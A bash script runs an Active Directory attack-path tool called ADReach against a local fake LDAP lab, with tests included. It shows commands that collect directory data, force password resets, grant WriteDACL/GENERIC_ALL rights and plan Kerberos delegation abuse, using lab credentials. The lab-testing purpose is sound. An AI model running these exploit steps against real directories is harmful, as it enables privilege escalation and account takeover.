#!/usr/bin/env bash
# Run ADReach end-to-end against the local fake AD LDAP lab server.
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
PORT="${ADREACH_LAB_PORT:-1389}"

setsid python3 "$ROOT/lab/samba_ad_standalone.py" --host 127.0.0.1 --port "$PORT" >/tmp/adreach-lab.log 2>&1 &
LAB_PID=$!
trap 'kill "$LAB_PID" 2>/dev/null || true' EXIT

for i in $(seq 1 30); do
  if nc -z 127.0.0.1 "$PORT"; then break; fi
  sleep 0.2
done
if ! nc -z 127.0.0.1 "$PORT"; then
  echo "error: lab LDAP server did not start" >&2
  cat /tmp/adreach-lab.log >&2
  exit 1
fi

export ADREACH_LAB_MODE=1
export ADREACH_LAB_SERVER="ldap://127.0.0.1:$PORT"
export ADREACH_LAB_BASE_DN="DC=lab,DC=local"
export ADREACH_LAB_USER="CN=admin,CN=Users,DC=lab,DC=local"
export ADREACH_LAB_PASSWORD="secret"
export ADREACH_LAB_SOURCE="alice"

echo "== pytest (unit + lab integration) =="
cd "$ROOT"
python3 -m pytest -q

echo "== CLI: collect =="
ADREACH_PASSWORD="secret" python3 -m adreach.cli collect \
  --server "ldap://127.0.0.1:$PORT" \
  --base-dn "DC=lab,DC=local" \
  --username "CN=admin,CN=Users,DC=lab,DC=local" \
  --password "secret" \
  --output /tmp/adreach-lab-data.json

echo "== CLI: paths =="
python3 -m adreach.cli paths --input /tmp/adreach-lab-data.json --from alice --format human

echo "== CLI: exploit (dry-run) =="
python3 -m adreach.cli exploit --input /tmp/adreach-lab-data.json --from alice --base-dn "DC=lab,DC=local"

echo "== CLI: exploit (confirmed) =="
python3 -m adreach.cli exploit --input /tmp/adreach-lab-data.json --from alice \
  --server "ldap://127.0.0.1:$PORT" \
  --base-dn "DC=lab,DC=local" \
  --username "CN=admin,CN=Users,DC=lab,DC=local" \
  --password "secret" \
  --new-password "LabReset!2026" \
  --confirm --run --operator lab \
  --audit-log /tmp/adreach-lab-audit.json

echo "== WriteOwner / WriteDACL demo =="
python3 -m adreach.cli exploit --input /tmp/adreach-lab-data.json --from reader \
  --to "svc-delegate" --base-dn "DC=lab,DC=local" \
  --server "ldap://127.0.0.1:$PORT" \
  --username "CN=admin,CN=Users,DC=lab,DC=local" \
  --password "secret" \
  --actor-sid "S-1-5-21-1000-1001-3000" \
  --confirm --run --operator lab

python3 -m adreach.cli exploit --input /tmp/adreach-lab-data.json --from reader \
  --to "svc-target" --base-dn "DC=lab,DC=local" \
  --server "ldap://127.0.0.1:$PORT" \
  --username "CN=admin,CN=Users,DC=lab,DC=local" \
  --password "secret" \
  --actor-sid "S-1-5-21-1000-1001-3000" --right GENERIC_ALL \
  --confirm --run --operator lab

echo "== Delegation Kerberos plan =="
python3 -m adreach.cli exploit --input /tmp/adreach-lab-data.json --from svc-delegate \
  --base-dn "DC=lab,DC=local" --delegation-target "cifs/dc01.lab.local" \
  --confirm --run --operator lab

echo "== Audit trail =="
cat /tmp/adreach-lab-audit.json
